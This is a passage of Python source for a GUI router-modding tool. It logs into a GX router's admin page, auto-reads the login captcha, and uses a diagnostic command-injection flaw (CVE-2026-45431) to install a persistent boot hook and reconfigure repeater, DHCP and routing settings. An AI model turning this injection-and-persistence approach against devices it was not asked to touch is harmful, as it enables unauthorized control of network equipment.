    def clear_log(self):
        self.log_txt.delete("1.0", "end")

    # ------------------------------------------------------------------ operation lock / helpers
    def _set_actions_enabled(self, enabled):
        for btn in getattr(self, "_action_buttons", []):
            try:
                btn.state(["!disabled"] if enabled else ["disabled"])
            except tk.TclError:
                pass

    def _begin_operation(self, name):
        """Reserve the single-operation slot (main thread only)."""
        if getattr(self, "_op_active", False):
            self.log(
                f"Cannot start '{name}': another operation is already running. "
                "Wait for it to finish."
            )
            self.status.set("Busy - another operation is running")
            return False
        self._op_active = True
        self._set_actions_enabled(False)
        self.status.set(f"{name} ...")
        return True

    def _end_operation(self):
        """Release the operation slot (main thread only)."""
        self._op_active = False
        self._set_actions_enabled(True)

    def _finish_operation(self):
        """Release the slot from a worker thread via the Tk event loop."""
        if threading.current_thread() is threading.main_thread():
            self._end_operation()
        else:
            try:
                self.after(0, self._end_operation)
            except Exception:
                pass

    def _read_connection_fields(self):
        return (
            self.ent_router_ip.get().strip(),
            self.ent_user.get().strip(),
            self.ent_pass.get().strip(),
            self.ent_src_ip.get().strip(),
        )

    def _read_apply_fields(self):
        router_ip, user, password, src_ip = self._read_connection_fields()
        return (
            router_ip, user, password, src_ip,
            self.ent_up_ssid.get().strip(),
            self.ent_up_psk.get().strip(),
        )

    def _make_engine(self, router_ip, user, password, src_ip, up_ssid="", up_psk=""):
        return RepeaterEngine(
            router_ip, user, password, src_ip, up_ssid, up_psk, self.log,
            source_cb=self._set_source_ip,
        )

    def _set_source_ip(self, ip):
        if not ip:
            return
        if threading.current_thread() is not threading.main_thread():
            try:
                self.after(0, self._set_source_ip, ip)
            except Exception:
                pass
            return
        if self.ent_src_ip.get().strip() != ip:
            self.ent_src_ip.delete(0, "end")
            self.ent_src_ip.insert(0, ip)

    def _apply_detected_target(self, ip, src, note):
        """Main-thread UI update when the target router/src IP was auto-detected."""
        if ip and ip != self.ent_router_ip.get().strip():
            self.ent_router_ip.delete(0, "end")
            self.ent_router_ip.insert(0, ip)
        if src and src != self.ent_src_ip.get().strip():
            self.ent_src_ip.delete(0, "end")
            self.ent_src_ip.insert(0, src)
        if note:
            self.log(note)

    def _resolve_target_for_op(self, router_ip, src_ip):
        """Find the GX admin UI (stale Router IP / source IP recovery)."""
        ip, src, note = resolve_reachable_gx_router(router_ip, src_ip)
        if ip != router_ip or src != src_ip or note:
            if threading.current_thread() is threading.main_thread():
                self._apply_detected_target(ip, src, note)
            else:
                try:
                    self.after(0, self._apply_detected_target, ip, src, note)
                except Exception:
                    pass
        return ip, src

    def detect_my_ip(self):
        router_ip = self.ent_router_ip.get().strip() or "192.168.1.250"
        local = detect_local_ip(router_ip)
        if local:
            self.ent_src_ip.delete(0, "end")
            self.ent_src_ip.insert(0, local)
            self.log(f"Detected source IP: {local}")
        else:
            self.log("Could not detect source IP automatically.")

    def _set_router_ip(self, ip, refresh_source=False):
        """Update the Router IP field after an automatic LAN IP change or reset."""
        if self.ent_router_ip.get().strip() != ip:
            self.ent_router_ip.delete(0, "end")
            self.ent_router_ip.insert(0, ip)
        local = self.ent_src_ip.get().strip()
        if refresh_source:
            local = find_gx_source_for(ip, local, timeout=1.5) or detect_local_ip(ip)
            if local and local != self.ent_src_ip.get().strip():
                self.ent_src_ip.delete(0, "end")
                self.ent_src_ip.insert(0, local)
        if local and local != self.ent_src_ip.get().strip():
            self.log(f"Updated Router IP to {ip} (source IP {local})")
        else:
            self.log(f"Updated Router IP to {ip}")

    # ------------------------------------------------------------------ site survey
    def scan_networks(self):
        if not self._begin_operation("Site survey"):
            return
        fields = self._read_connection_fields()
        if not all(fields):
            self._end_operation()
            messagebox.showerror(
                "Missing info", "Fill Router IP, Username, Password, and Source IP first."
            )
            return
        threading.Thread(target=self._scan_thread, args=fields, daemon=True).start()

    def _scan_thread(self, router_ip=None, user=None, password=None, src_ip=None):
        if router_ip is None:
            router_ip, user, password, src_ip = self._read_connection_fields()
        try:
            if not all([router_ip, user, password, src_ip]):
                self.after(0, lambda: messagebox.showerror(
                    "Missing info", "Fill Router IP, Username, Password, and Source IP first."))
                return
            router_ip, src_ip = self._resolve_target_for_op(router_ip, src_ip)
            eng = self._make_engine(router_ip, user, password, src_ip)
            eng.login()
            nets = eng.site_survey()
            self.after(0, lambda nets=nets: self._show_survey(nets))
            self.after(0, lambda n=len(nets): self.log(f"Site survey done: {n} network(s) found."))
            self.after(0, lambda n=len(nets): self.status.set(f"Survey: {n} network(s)"))
        except Exception as exc:
            self.after(0, lambda e=exc: self.log(f"Survey error: {e}"))
            self.after(0, lambda e=exc: messagebox.showerror("Site survey failed", str(e)))
        finally:
            self._finish_operation()

    def _show_survey(self, nets):
        self.survey_list.delete(0, "end")
        self.survey_networks = nets
        if not nets:
            self.survey_list.insert("end", "(no networks found - type SSID manually)")
            return
        for ssid, bssid, channel, encrypt in nets:
            disp = f"{ssid:32s}  ch={channel:>3}  {encrypt}"
            self.survey_list.insert("end", disp)

    def _on_survey_select(self, evt):
        idx = self.survey_list.curselection()
        if not idx:
            return
        ssid = self.survey_networks[idx[0]][0]
        self.ent_up_ssid.delete(0, "end")
        self.ent_up_ssid.insert(0, ssid)
        self.log(f"Selected upstream SSID: {ssid}")

    # ------------------------------------------------------------------ read-only state check
    def check_state_threaded(self):
        if not self._begin_operation("Checking repeater state"):
            return
        fields = self._read_connection_fields()
        if not all(fields):
            self._end_operation()
            messagebox.showerror(
                "Missing info", "Fill Router IP, Username, Password, and Source IP first."
            )
            return
        threading.Thread(target=self._check_state_thread, args=fields, daemon=True).start()

    def _check_state_thread(self, router_ip=None, user=None, password=None, src_ip=None):
        if router_ip is None:
            router_ip, user, password, src_ip = self._read_connection_fields()
        try:
            if not all([router_ip, user, password, src_ip]):
                self.after(0, lambda: messagebox.showerror(
                    "Missing info", "Fill Router IP, Username, Password, and Source IP first."))
                return
            router_ip, src_ip = self._resolve_target_for_op(router_ip, src_ip)
            eng = self._make_engine(router_ip, user, password, src_ip)
            eng.login()
            results = eng.check_state_readonly()
            self.after(0, lambda res=results: self._update_state_ui(res))
            self.after(0, lambda: self.status.set("Read-only state checked"))
        except Exception as exc:
            self.after(0, lambda e=exc: self.log(f"State check error: {e}"))
            self.after(0, lambda: self.state_status.set("Status: error"))
        finally:
            self._finish_operation()

    def _update_state_ui(self, r):
        """Show the derived state (FIXED / NOT FIXED and each condition) in the UI."""
        s = summarize_state(r)
        lk = s["link"]

        self.state_status.set(f"Status: {'FIXED ✓' if s['fixed'] else 'NOT FIXED'}")
        self.state_repeater.set(
            f"Repeater: {'ON' if s['repeater_ok'] else 'OFF'}  "
            f"(mib={s['rep_mib'] or '--'}, flash={s['rep_flash'] or '--'})"
        )
        self.state_a4.set(
            f"a4_enable: {'OFF' if s['a4_off'] else 'ON'}  "
            f"({' '.join(s['a4_bytes']) or '--'})"
        )
        if s["uplink_ok"] and s["uplink_enabled"]:
            uplink_txt = f"ON  ({s['uplink_ssid']})"
        elif not s["uplink_enabled"]:
            uplink_txt = f"DISABLED  (wlanDisabled={s['uplink_disabled'] or '--'})"
        else:
            uplink_txt = (
                f"OFF  (wlanMode={s['uplink_mode'] or '--'}, "
                f"ssid={s['uplink_ssid'] or '--'})"
            )
        self.state_uplink.set("Uplink: " + uplink_txt)
        self.state_link.set(
            f"Link: {'OK' if s['link_net_ok'] else 'DOWN'}  "
            f"(up={int(lk['up'])}, assoc={int(lk['active'])}, "
            f"br0={int(lk['in_bridge'])}, net={'OK' if lk['ping'] else 'NO'})"
        )
        if s["dhcp_off"]:
            dhcp_txt = "OFF  (mib=0, flash=0, xml=0, udhcpd=stopped)"
        elif s["dhcp_mib"] != s["dhcp_flash"]:
            dhcp_txt = (
                f"MISMATCH  (mib={s['dhcp_mib'] or '--'}, "
                f"flash={s['dhcp_flash'] or '--'})"
            )
        else:
            dhcp_txt = (
                f"ON/INCOMPLETE  (mib={s['dhcp_mib'] or '--'}, "
                f"flash={s['dhcp_flash'] or '--'}, "
                f"xml={'0' if s['dhcp_xml_ok'] else '?'}, "
                f"udhcpd={'stopped' if s['no_udhcpd'] else 'RUNNING'})"
            )
        self.state_dhcp.set("DHCP: " + dhcp_txt)
        if s["hook_ok"]:
            hook_txt = "OK  (running)" if s["hook_running"] else "OK  (not running now)"
        else:
            hook_txt = "NONE"
        self.state_hook.set("Boot hook: " + hook_txt)
        if hasattr(self, "state_lan"):
            if s.get("lan_ip"):
                if s.get("lan_conflict"):
                    lan_txt = (
                        f"{s['lan_ip']}  CONFLICT with main router "
                        "(will be changed automatically on Apply)"
                    )
                else:
                    lan_txt = s["lan_ip"]
                    if s.get("lan_subnet"):
                        lan_txt += f"  mask {s['lan_subnet']}"
            else:
                lan_txt = "--"
            self.state_lan.set("LAN IP: " + lan_txt)
        if hasattr(self, "state_route"):
            if s.get("default_route_ok"):
                self.state_route.set("Default route: OK  (via 192.168.1.1)")
            else:
                gw = extract_value(results.get("default_route", "")) or "--"
                self.state_route.set(f"Default route: {gw}")
        if hasattr(self, "state_internet"):
            if s.get("internet_ok"):
                self.state_internet.set("Internet: OK  (8.8.8.8 reachable)")
            else:
                self.state_internet.set("Internet: --  (not checked or unreachable)")

        self.log(
            "State summary: "
            f"repeater={'ON' if s['repeater_ok'] else 'OFF'}, "
            f"a4={'OFF' if s['a4_off'] else 'ON'}, "
            f"uplink={'ON' if (s['uplink_ok'] and s['uplink_enabled']) else 'OFF'}, "
            f"link={'OK' if s['link_net_ok'] else 'DOWN'}, "
            f"dhcp={'OFF' if s['dhcp_off'] else 'ON'}, "
            f"lan={s.get('lan_ip') or '--'}{'(CONFLICT)' if s.get('lan_conflict') else ''}, "
            f"boot_hook={'OK' if s['hook_ok'] else 'NONE'} -> "
            f"{'FIXED' if s['fixed'] else 'NOT FIXED'}"
        )
        if not s["fixed"]:
            self.log("  Missing: " + s["missing_text"])

    # ------------------------------------------------------------------ intent check (pre-flight)
    def intent_check_threaded(self):
        if not self._begin_operation("Intent check"):
            return
        fields = self._read_connection_fields()
        if not all(fields):
            self._end_operation()
            messagebox.showerror(
                "Missing info", "Fill Router IP, Username, Password, and Source IP first."
            )
            return
        threading.Thread(target=self._intent_worker, args=fields, daemon=True).start()

    def _intent_worker(self, router_ip, user, password, src_ip):
        try:
            self._run_intent_check(router_ip, user, password, src_ip)
        except Exception as exc:
            self.after(0, lambda e=exc: self.log(f"Intent check error: {e}"))
            self.after(0, lambda e=exc: messagebox.showerror("Intent check failed", str(e)))
            self.after(0, lambda: self.intent_status.set("Intent: error"))
        finally:
            self._finish_operation()

    def _run_intent_check(self, router_ip=None, user=None, password=None, src_ip=None):
        if router_ip is None:
            router_ip, user, password, src_ip = self._read_connection_fields()

        if not all([router_ip, user, password, src_ip]):
            if threading.current_thread() is threading.main_thread():
                messagebox.showerror(
                    "Missing info", "Fill Router IP, Username, Password, and Source IP first.")
            else:
                self.after(0, lambda: messagebox.showerror(
                    "Missing info", "Fill Router IP, Username, Password, and Source IP first."))
            return

        try:
            router_ip, src_ip = self._resolve_target_for_op(router_ip, src_ip)
            eng = self._make_engine(router_ip, user, password, src_ip)
            eng.login()

            # 1. Injection gate: is the router patchable at all?
            patchable = eng.verify_injection()

            # 2. Read current state (read-only)
            results = eng.check_state_readonly()
            s = summarize_state(results)
            self.after(0, lambda res=results: self._update_state_ui(res))

            # 3. Determine intent
            if not patchable:
                intent = "CANNOT APPLY - command injection blocked (CVE-fixed firmware)"
                missing_txt = "command injection is blocked"
            elif s["fixed"] and s["hook_ok"]:
                intent = "ALREADY FIXED - no patch needed"
                missing_txt = ""
            else:
                missing = list(s["missing"])
                if not s["hook_ok"]:
                    missing.append("boot hook missing (a4_enable would reset on reboot)")
                missing_txt = ", ".join(missing)
                intent = f"PATCH NEEDED - {missing_txt}"

            fixed = s["fixed"]
            self.after(0, lambda: self.intent_status.set(f"Intent: {intent}"))
            self.after(0, lambda: self.log(f"Intent check: injection={'OK' if patchable else 'BLOCKED'}, "
                                           f"repeater={'ON' if s['repeater_ok'] else 'OFF'}, "
                                           f"a4={'OFF' if s['a4_off'] else 'ON'}, "
                                           f"uplink={'ON' if (s['uplink_ok'] and s['uplink_enabled']) else 'OFF'}, "
                                           f"link={'OK' if s['link_net_ok'] else 'DOWN'}, "
                                           f"dhcp={'OFF' if s['dhcp_off'] else 'ON'}, "
                                           f"lan={s.get('lan_ip') or '--'}{('(CONFLICT)' if s.get('lan_conflict') else '')}, "
                                           f"boot_hook={'OK' if s['hook_ok'] else 'NONE'} -> {intent}"))

            if not patchable:
                self.after(0, lambda: messagebox.showwarning(
                    "Intent Check",
                    f"Router is NOT patchable:\n{intent}\n\n"
                    f"The repeater patch cannot be applied on this firmware."))
            elif s["fixed"] and s["hook_ok"]:
                self.after(0, lambda: messagebox.showinfo(
                    "Intent Check",
                    f"Router is already in the desired state:\n{intent}\n\n"
                    f"No patch is needed."))
            else:
                self.after(0, lambda: messagebox.showinfo(
                    "Intent Check",
                    f"Router can be patched:\n{intent}\n\n"
                    f"Click 'Apply Repeater Patch' to proceed."))

        except Exception as exc:
            self.after(0, lambda e=exc: self.log(f"Intent check error: {e}"))
            self.after(0, lambda e=exc: messagebox.showerror("Intent check failed", str(e)))
            self.after(0, lambda: self.intent_status.set("Intent: error"))

    # ------------------------------------------------------------------ apply patch
    def apply_patch_threaded(self):
        if not self._begin_operation("Apply repeater patch"):
            return
        fields = self._read_apply_fields()
        if not all(fields):
            self._end_operation()
            messagebox.showerror(
                "Missing info",
                "Please fill: Router IP, Username, Password, Source IP, "
                "Upstream SSID, and Upstream Password.",
            )
            return
        threading.Thread(target=self._apply_thread, args=fields, daemon=True).start()

    def _apply_thread(self, router_ip=None, user=None, password=None, src_ip=None,
                      up_ssid=None, up_psk=None):
        if router_ip is None:
            router_ip, user, password, src_ip, up_ssid, up_psk = self._read_apply_fields()

        if not all([router_ip, user, password, src_ip, up_ssid, up_psk]):
            self.after(0, lambda: messagebox.showerror(
                "Missing info",
                "Please fill: Router IP, Username, Password, Source IP, "
                "Upstream SSID, and Upstream Password."))
            self._finish_operation()
            return

        # Confirm before making changes
        self.after(0, lambda: self._confirm_and_apply(
            router_ip, user, password, src_ip, up_ssid, up_psk))

    def _confirm_and_apply(self, router_ip, user, password, src_ip, up_ssid, up_psk):
        ans = messagebox.askyesno(
            "Confirm Repeater Patch",
            f"This will reconfigure the router at {router_ip}:\n"
            f"  Upstream SSID: {up_ssid}\n"
            f"  Install boot hook (keeps a4_enable=0 and re-associates uplink at boot)\n"
            f"  Disable router DHCP server persistently (DHCP_MODE=0, MIB + flash)\n"
            f"  Uplink: WPA2 AES client mode (MBSSIB idx 5, wlanDisabled=0)\n"
            f"  Submit stock Basic Settings form (repeaterEnabled=ON, wlan_idx=1)\n"
            f"  Auto-change router LAN IP if it is the gateway IP (e.g. 192.168.1.1)\n"
            f"  Set a4_enable=0, restart radio and wait for association\n"
            f"  Verify REPEATER_ENABLED2, a4_enable, link, DHCP, LAN IP before reporting success\n\n"
            f"The router's own Wi-Fi name/password (idx 0) is left unchanged.\n"
            f"The radio restarts, so Wi-Fi clients (including this PC) may drop\n"
            f"briefly and must renew DHCP after the uplink is up. Continue?",
        )
        if not ans:
            self._end_operation()
            return
        # run the actual patch in a thread so the dialog returns
        threading.Thread(
            target=self._run_patch,
            args=(router_ip, user, password, src_ip, up_ssid, up_psk),
            daemon=True,
        ).start()

    # ------------------------------------------------------------------ factory reset UI
    def factory_reset_confirm(self):
        if not self._begin_operation("Factory reset"):
            return
        ans = messagebox.askyesno(
            "FACTORY RESET - WARNING",
            "THIS WILL ERASE ALL SETTINGS ON THE ROUTER:\n"
            "  Admin username/password\n"
            "  Wi-Fi name and password\n"
            "  Repeater patch (a4_enable, uplink, DHCP disable)\n"
            "  DHCP server settings\n\n"
            "The router will reboot to factory defaults.\n\n"
            "Make sure you have physical access to the router.\n"
            "Are you absolutely sure?",
            icon=messagebox.WARNING,
        )
        if not ans:
            self._end_operation()
            return
        # Second confirmation to prevent accidental clicks
        ans2 = messagebox.askyesno(
            "CONFIRM FACTORY RESET",
            "Final confirmation: reset the router to factory defaults now?",
            icon=messagebox.WARNING,
        )
        if not ans2:
            self._end_operation()
            return
        fields = self._read_connection_fields()
        if not all(fields):
            self._end_operation()
            messagebox.showerror(
                "Missing info", "Fill Router IP, Username, Password, and Source IP first."
            )
            return
        threading.Thread(target=self._run_factory_reset, args=fields, daemon=True).start()

    def _run_factory_reset(self, router_ip=None, user=None, password=None, src_ip=None):
        if router_ip is None:
            router_ip, user, password, src_ip = self._read_connection_fields()

        try:
            if not all([router_ip, user, password, src_ip]):
                self.after(0, lambda: messagebox.showerror(
                    "Missing info", "Fill Router IP, Username, Password, and Source IP first."))
                return
            router_ip, src_ip = self._resolve_target_for_op(router_ip, src_ip)
            old_host = router_ip
            eng = self._make_engine(router_ip, user, password, src_ip)
            eng.login()
            eng.factory_reset()

            # The reset returns the router to its factory LAN IP.  Update the
            # GUI immediately so later state checks do not keep hitting the old
            # address (e.g. 192.168.1.250) and timing out.
            self.after(0, lambda: self._set_router_ip(DEFAULT_ROUTER_IP, refresh_source=False))
            self.after(0, lambda: self.state_status.set("Status: reset pending"))
            self.after(0, lambda: self.state_repeater.set("Repeater: --"))
            self.after(0, lambda: self.state_a4.set("a4_enable: --"))
            self.after(0, lambda: self.state_uplink.set("Uplink: --"))
            self.after(0, lambda: self.state_link.set("Link: --"))
            self.after(0, lambda: self.state_dhcp.set("DHCP: --"))
            self.after(0, lambda: self.state_hook.set("Boot hook: --"))
            self.after(0, lambda: self.state_lan.set("LAN IP: --"))

            self.after(0, lambda: self.status.set(
                f"Waiting for router at {DEFAULT_ROUTER_IP} to reboot ..."))
            eng.host = DEFAULT_ROUTER_IP
            back = False
            try:
                eng._wait_for_router(timeout=60)
                back = True
            except Exception:
                back = False
            if not back and old_host != DEFAULT_ROUTER_IP:
                # If the router still answers at its old address, the reset was
                # not applied.  Do not report a false success.
                eng.host = old_host
                try:
                    eng._wait_for_router(timeout=5)
                    still_old = True
                except Exception:
                    still_old = False
                if still_old:
                    self.after(0, lambda: self._set_router_ip(old_host, refresh_source=False))
                    raise RuntimeError(
                        f"Factory reset was not applied - router still answers at {old_host}"
                    )

            if back:
                self.log(
                    f"FACTORY RESET DONE. Router is back online at {DEFAULT_ROUTER_IP} "
                    "with factory-default settings. Router IP field updated. "
                    "Log in with the default credentials (admin / device password)."
                )
                self.after(0, lambda: self.status.set(
                    f"Factory reset done - router at {DEFAULT_ROUTER_IP}"))
                msg = (
                    "Factory reset completed.\n"
                    f"The router is back online at {DEFAULT_ROUTER_IP} with default settings.\n"
                    "The Router IP field was updated automatically.\n"
                    "You will need to log in again with the default credentials."
                )
            else:
                self.log(
                    f"Factory reset request sent. Router at {DEFAULT_ROUTER_IP} is still "
                    "rebooting (not answering yet). Router IP field updated - wait a "
                    "minute, then click 'Check current repeater state'."
                )
                self.after(0, lambda: self.status.set(
                    f"Factory reset sent - router at {DEFAULT_ROUTER_IP} still rebooting"))
                msg = (
                    "Factory reset request was accepted.\n"
                    f"The router is still rebooting; it will come up at {DEFAULT_ROUTER_IP}.\n"
                    "The Router IP field was updated automatically.\n"
                    "Wait a minute, then click 'Check current repeater state'."
                )
            self.after(0, lambda m=msg: messagebox.showinfo("Factory Reset", m))
        except Exception as exc:
            self.after(0, lambda e=exc: self.log(f"Factory reset error: {e}"))
            self.after(0, lambda e=exc: messagebox.showerror("Factory reset failed", str(e)))
        finally:
            self._finish_operation()

    def _run_patch(self, router_ip, user, password, src_ip, up_ssid, up_psk):
        eng = None
        new_lan_ip = None
        try:
            router_ip, src_ip = self._resolve_target_for_op(router_ip, src_ip)
            eng = self._make_engine(router_ip, user, password, src_ip, up_ssid, up_psk)
            eng.login()
            # Hard gate: do not touch the router unless the diagnostic command
            # injection actually executes. Patched firmware (CVE-2026-45431)
            # ignores the injected command, and continuing would silently do
            # nothing while still showing "Success".
            if not eng.verify_injection():
                raise RuntimeError(
                    "Command injection is blocked on this router firmware "
                    "(CVE-2026-45431 is fixed). The repeater patch cannot be "
                    "applied on this firmware. No settings were changed."
                )

            # 0. Resolve a LAN-IP conflict BEFORE the uplink bridge is enabled.
            #    Once the repeater bridge is up, both this router and the main
            #    router claim the gateway IP (192.168.1.1); the main router can
            #    win ARP/DHCP and the GX admin UI becomes hard to reach.  The
            #    stock LAN Interface form also persists the new address, so the
            #    later repeater enable and reboot keep it.
            self.after(0, lambda: self.status.set("Checking router LAN IP for conflict..."))
            new_lan_ip = eng.resolve_lan_ip_conflict(probe_via_uplink=False)
            if new_lan_ip:
                self.after(0, lambda ip=new_lan_ip: self._set_router_ip(ip, refresh_source=False))
                self.after(0, lambda ip=new_lan_ip: self.log(f"Router LAN IP changed automatically to {ip}"))

            # 1. Persistent boot hook (write + verify file content first).
            self.after(0, lambda: self.status.set("Installing persistent boot hook..."))
            eng.persist_across_reboot()

            # 2. Start the hook loop now: it sets a4_enable=0, forces one
            #    re-association and then keeps a4_enable=0 during the radio
            #    restart that the stock form below triggers.
            self.after(0, lambda: self.status.set("Starting boot hook loop..."))
            eng.start_hook_live()

            # 3. Disable this router's DHCP server persistently.
            self.after(0, lambda: self.status.set("Disabling router DHCP server..."))
            eng.disable_dhcp_server()

            # 4. Configure the client uplink entry (MBSSIB idx 5) and commit.
            self.after(0, lambda: self.status.set("Configuring client uplink..."))
            eng.configure_uplink(up_ssid, up_psk)
            eng.commit()

            # 5. Stock Basic Settings form with repeaterEnabled=ON + radio restart.
            self.after(0, lambda: self.status.set("Submitting repeater form (radio restart)..."))
            eng.enable_universal_repeater()
            eng.commit()

            # 5b. Safety net: re-check the LAN IP after the repeater form.  In
            #     the normal flow step 0 already moved it; if the conflict only
            #     appeared now (or step 0 could not run), handle it here via
            #     the stock LAN Interface form with probing on the live uplink.
            self.after(0, lambda: self.status.set("Re-checking router LAN IP for conflict..."))
            late_lan_ip = eng.resolve_lan_ip_conflict()
            if late_lan_ip and not new_lan_ip:
                new_lan_ip = late_lan_ip
                self.after(0, lambda ip=new_lan_ip: self._set_router_ip(ip, refresh_source=False))
                self.after(0, lambda ip=new_lan_ip: self.log(f"Router LAN IP changed automatically to {ip}"))

            # 6. Make sure a4_enable=0 is in effect after the restart.
            self.after(0, lambda: self.status.set("Verifying a4_enable=0..."))
            eng.apply_a4_fix(force_reassoc=False)

            # 7. Wait until the uplink associates in 3-address mode and reaches
            #    the upstream gateway through the repeater bridge.
            self.after(0, lambda: self.status.set("Waiting for uplink association..."))
            eng.wait_for_uplink_association(timeout=120)

            # 7b. Add default route so the router itself can reach the internet
            #     through the uplink.  Also in the boot hook for persistence.
            self.after(0, lambda: self.status.set("Adding default route to upstream..."))
            eng.inject("route add default gw 192.168.1.1", "add default route", log_output=False)

            # 8. Final read-only verification. Never report success unless every
            #    condition holds (raises otherwise).
            results = eng.check_state_readonly()
            s = summarize_state(results)
            self.after(0, lambda res=results: self._update_state_ui(res))
            if not s["fixed"]:
                raise RuntimeError(
                    "Repeater verification failed - state is NOT FIXED: "
                    + s["missing_text"]
                )

            self.after(0, lambda: self.log("DONE. Repeater active and verified (FIXED)."))
            self.after(0, lambda: self.status.set(f"Repeater active - verified FIXED (router {eng.host})"))
            lan_line = ""
            if new_lan_ip:
                lan_line = (
                    f"Router LAN IP auto-changed: {router_ip} -> {new_lan_ip}\n"
                    "(it conflicted with the main router, which uses the same gateway IP)\n"
                )
            success_msg = (
                "Repeater is active and verified (state FIXED)!\n\n"
                f"Upstream SSID: {up_ssid}\n"
                f"Router admin IP: {eng.host}\n"
                + lan_line +
                "wlan1-vxd is associated and bridged in br0.\n"
                "a4_enable=0 held by the boot hook.\n"
                "Router DHCP server disabled (upstream router assigns IPs).\n"
                "The router's own Wi-Fi (index 0) is unchanged.\n\n"
                "Devices on this router's Wi-Fi must renew DHCP / reconnect so\n"
                "they get an IP and gateway from the upstream router.\n\n"
                "The boot hook keeps this working after a reboot (optional test:\n"
                "reboot the router, then click 'Check current repeater state')."
            )
            self.after(0, lambda msg=success_msg: messagebox.showinfo("Success", msg))
        except Exception as exc:
            self.after(0, lambda e=exc: self.log(f"ERROR: {e}"))
            # Try to show the real state after a failure (best effort).
            if eng is not None:
                try:
                    results = eng.check_state_readonly()
                    self.after(0, lambda res=results: self._update_state_ui(res))
                except Exception as check_exc:
                    self.after(0, lambda e=check_exc: self.log(f"Post-failure state check failed: {e}"))
            self.after(0, lambda: self.status.set("Patch failed - see log and state"))
            self.after(0, lambda e=exc: messagebox.showerror("Patch failed", str(e)))
        finally:
            self._finish_operation()


class RepeaterEngine:
    """Core logic: login via router web API, site survey, inject commands, patch."""

    def __init__(self, host, user, password, src_ip, up_ssid, up_psk, log_func,
                 source_cb=None):
        self.host = host
        self.user = user
        self.password = password
        self.src_ip = src_ip
        self.up_ssid = up_ssid
        self.up_psk = up_psk
        self.log = log_func
        # Optional callback(new_ip) so the GUI can update its source IP field.
        self.source_cb = source_cb

    def _notify_source_ip(self):
        cb = getattr(self, "source_cb", None)
        if cb:
            try:
                cb(self.src_ip)
            except Exception:
                pass

    def _recover_source_ip(self, exc=None):
        """Refresh self.src_ip when the old source address is no longer usable.

        WinError 10049 (EADDRNOTAVAIL) / EADDRNOTAVAIL happens when the PC's
        adapter address disappears (e.g. Wi-Fi reconnects with a new DHCP lease
        or the interface resets).  Retrying with the same stale source IP can
        never succeed, so find a local address that actually reaches the GX
        admin page and switch to it.
        """
        if self._is_ipv6_host():
            return False
        if isinstance(exc, OSError):
            err = getattr(exc, "winerror", None) or getattr(exc, "errno", None)
            # EADDRNOTAVAIL (10049/99): address not assigned - must recover.
            # EHOSTUNREACH (10065): target unreachable from this source - try
            # another local interface that reaches the GX.
            if err not in (10049, 99, 10065) and local_ip_exists(self.src_ip):
                return False
        new_ip = find_gx_source_for(self.host, self.src_ip, timeout=1.5)
        if not new_ip or new_ip == self.src_ip:
            return False
        old = self.src_ip
        self.src_ip = new_ip
        self.log(f"  Source IP changed: {old} -> {new_ip}")
        self._notify_source_ip()
        return True

    # ---------------------------------------------------------------- http
    def _is_ipv6_host(self):
        return ":" in str(self.host or "")

    def _url_host(self):
        return f"[{self.host}]" if self._is_ipv6_host() else self.host

    def _http_conn(self, timeout):
        if self._is_ipv6_host():
            # Link-local host string already carries %zone (interface index).
            return http.client.HTTPConnection(self.host, 80, timeout=timeout)
        return http.client.HTTPConnection(
            self.host, 80, timeout=timeout, source_address=(self.src_ip, 0)
        )

    def _raw_post(self, path, body, referer=None, timeout=15, retries=0):
        headers = {
            "User-Agent": "Mozilla/5.0",
            "Content-Type": "application/x-www-form-urlencoded",
            "Connection": "close",
        }
        if referer:
            headers["Referer"] = f"http://{self._url_host()}{referer}"
        last_exc = None
        for attempt in range(retries + 1):
            conn = None
            try:
                conn = self._http_conn(timeout)
                conn.request("POST", path, body=body, headers=headers)
                resp = conn.getresponse()
                data = resp.read()
                return resp.status, dict(resp.getheaders()), data
            except OSError as exc:
                last_exc = exc
                if attempt >= retries:
                    raise
                changed = self._recover_source_ip(exc)
                self.log(
                    f"  POST {path} network error ({exc!r}); "
                    + ("source IP refreshed, " if changed else "")
                    + f"retrying ({attempt + 1}/{retries}) ..."
                )
                if not changed:
                    time.sleep(0.5)
            finally:
                if conn is not None:
                    try:
                        conn.close()
                    except Exception:
                        pass
        raise last_exc

    def _raw_get(self, path, timeout=12, retries=2):
        headers = {"User-Agent": "Mozilla/5.0", "Connection": "close"}
        last_exc = None
        for attempt in range(retries + 1):
            conn = None
            try:
                conn = self._http_conn(timeout)
                conn.request("GET", path, headers=headers)
                resp = conn.getresponse()
                data = resp.read()
                return resp.status, dict(resp.getheaders()), data
            except OSError as exc:
                last_exc = exc
                if attempt >= retries:
                    raise
                changed = self._recover_source_ip(exc)
                if not changed:
                    time.sleep(0.4)
            finally:
                if conn is not None:
                    try:
                        conn.close()
                    except Exception:
                        pass
        raise last_exc

    # ---------------------------------------------------------------- login
    def _login_once(self):
        self.log(f"Logging into http://{self._url_host()}/admin/login.asp from {self.src_ip} ...")
        st, hd, body = self._raw_get("/admin/login.asp", timeout=10, retries=0)
        text = body.decode("utf-8", "replace")
        m = re.search(r'code\s*=\s*"([^"]+)"', text)
        if not m:
            raise RuntimeError(
                f"Could not read captcha from login page (HTTP {st}, not the GX login page)"
            )
        captcha = m.group(1)
        self.log(f"  Captcha auto-read: {captcha}")

        post = urllib.parse.urlencode({
            "username": self.user,
            "password": self.password,
            "captchaTextBox": captcha,
            "save": "Login",
            "submit-url": "/admin/login.asp",
        })
        st, hd, body = self._raw_post(
            "/boaform/admin/formLogin", post, referer="/admin/login.asp", retries=1
        )
        txt = body.decode("utf-8", "replace")
        low = txt.lower()
        location = hd.get("Location") or hd.get("location") or ""
        if st == 301 and location == "/":
            self.log("  Login OK")
            return
        # The router binds the admin session to the source IP and allows only
        # one admin login at a time.  Re-posting login from the same IP while
        # our own session is active reports "you have logined" - that is fine.
        if "you have logined" in low or "already logined" in low:
            self.log("  Already logged in (session active from this source IP)")
            return
        if "another user have logined" in low:
            raise RuntimeError(
                "Another admin session is already logged in on the router "
                "(only one login is allowed at a time). Log out there or wait "
                "up to 5 minutes for the session to expire, then retry."
            )
        raise RuntimeError(f"Login failed: HTTP {st} - {txt[:200]}")

    def login(self):
        """Log in, retrying transient network/source-IP failures."""
        attempts = 3
        last_exc = None
        for attempt in range(attempts):
            try:
                self._login_once()
                return
            except (OSError, http.client.HTTPException) as exc:
                last_exc = exc
                changed = self._recover_source_ip(exc if isinstance(exc, OSError) else None)
                if attempt >= attempts - 1:
                    break
                self.log(
                    f"  Login network error ({exc!r}); "
                    + ("source IP refreshed, " if changed else "")
                    + f"retrying ({attempt + 1}/{attempts}) ..."
                )
